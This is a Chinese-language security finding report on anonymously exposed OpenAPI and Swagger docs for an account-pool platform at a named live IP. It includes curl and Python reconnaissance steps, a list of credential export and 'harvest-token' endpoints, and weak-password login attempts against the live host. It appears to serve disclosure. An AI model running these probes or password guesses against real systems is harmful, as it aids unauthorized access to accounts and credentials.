# Kiro 订阅管理平台 Swagger/OpenAPI 匿名公开 → 后台账号池字段结构与取凭据端点全泄露

## 一句话
`/openapi.json`（51,456B）、`/docs`、`/redoc` 全部匿名 200，完整暴露 47 条业务路由与 securitySchemes；`AccountDetailOut` schema 明确列出 `github_pass` / `totp_secret` / `totp_now` / `profile_arn` / `has_refresh_token` / `token_expires_at` 等字段，`AccountImportIn` 说明为「账户----密码----2FA」，等于公开声明该平台托管成套 Kiro/GitHub 账号池的明文口令与 TOTP 种子，并同时给出 `/api/admin/accounts/{id}/export`、`/api/tasks/{id}/harvest-token` 等取凭据端点路径。

## 前置条件
1. 目标高位端口可达（本例 `http://46.232.249.199:8200`，HTTP 明文）。
2. **无需任何账号/Cookie/令牌**。
3. 必须直连 `curl --noproxy '*'`（走代理会改写响应 = 假阴性）。

## 复现步骤

### 1) 主判据：匿名读完整 OpenAPI
```bash
curl -sS --noproxy '*' -D - http://<target>:8200/openapi.json -o openapi.json
wc -c openapi.json
```
期望：`HTTP/1.1 200 OK`、`content-type: application/json`、约 51,456B。
```bash
python3 -c "import json;d=json.load(open('openapi.json'));print(d['info']['title'],d['info']['version']);print(len(d['paths']));print(d['components']['securitySchemes'])"
```
期望：`Kiro 订阅管理平台 1.0.0` / 47 / `{'OAuth2PasswordBearer': {'tokenUrl': '/api/auth/login', ...}}`

### 2) 确认 UI 副本同样匿名
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://<target>:8200/docs
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://<target>:8200/redoc
```
均 200；`/docs` 的 Swagger UI 里 `url='/openapi.json'`。

### 3) 关键字段结构（核心证据）
```bash
python3 - <<'EOF'
import json
d=json.load(open('openapi.json'))
s=d['components']['schemas']
print(json.dumps(s['AccountDetailOut']['properties'], ensure_ascii=False, indent=1))
print(s['AccountImportIn'].get('description'))
print(s['AccountImportIn']['properties'].get('separator'))
EOF
```
期望看到 `github_user / email / github_pass / totp_secret / totp_now / profile_arn / machine_id / has_refresh_token / token_valid / token_expires_at / ide_token_at / ide_token_error / claimed_by / claimed_by_name / usage`；`AccountImportIn.description` 含「每行一个账户: 账户----密码----2FA」；`separator` 默认 `----`。

### 4) 完整后台枚举面（从 paths 直接列）
`/api/admin/accounts`(GET 分页+status+q)、`/api/admin/accounts/{id}`、`/api/admin/accounts/{id}/export`、`/api/admin/accounts/{id}/harvest-token`、`/api/admin/accounts/publish/bulk`、`/api/admin/users`(GET/POST/PATCH/DELETE)、`/api/admin/settings`(GET/PUT)、`/api/admin/stats`、`/api/admin/audit`、`/api/admin/tasks`、`/api/admin/settlement/*`、`/api/pool`、`/api/plans`、`/api/invites`、`/api/my/tasks`、`/api/tasks/{id}/export`、`/api/tasks/{id}/harvest-token`。

### 5) 鉴权对照（证明只是文档未收口，不是接口裸奔）
```bash
for p in /api/admin/accounts /api/pool /api/plans /api/auth/me /api/admin/settings /api/admin/stats; do
  echo -n "$p -> "; curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://<target>:8200$p"
done
```
全部 401 `{"detail":"未认证或登录已过期"}`。
弱口令对照（仅少量验证，避免触发锁定）：`POST /api/auth/login`（form）admin/admin、admin/123456、admin/admin123、root/root、test/test → 全 401「用户名或密码错误」；`GET /api/auth/invite/{admin|test|888888}` → 404「邀请码无效或已停用」。

## 影响与边界
- 泄露的是**接口结构 + 字段名**，不含任何账号数据。
- 但它把「后台托管整套明文 GitHub 口令 + TOTP 种子」这一事实、精确字段名以及 `/export`、`/harvest-token` 两个一步取凭据端点全部前置公开，为后续任一鉴权突破（弱口令 / JWT / 邀请码 / IDOR）提供即用蓝图，属高价值侦察面。
- 定级 low（无数据面泄露）。

## 失败时常见原因
1. 走了 mitm/平台代理 → 响应被改写或 000（最常见）。
2. 端口打错（同宿主另有 5601/8010/9898 等独立系统）。
3. 服务为定制 FastAPI 且关闭了 docs（`openapi_url=None`）→ /openapi.json 404；此时可尝试 `/api/openapi.json`、`/openapi.yaml`。
4. 拿 `/docs` 200 但 `/openapi.json` 401 → 文档 UI 存在但 spec 加了鉴权，需从 UI 引用的实际 URL 取。

## 证伪条件
- `GET /openapi.json` 返回 401/404；
- 或 `AccountDetailOut` 不含 `github_pass` / `totp_secret` 字段。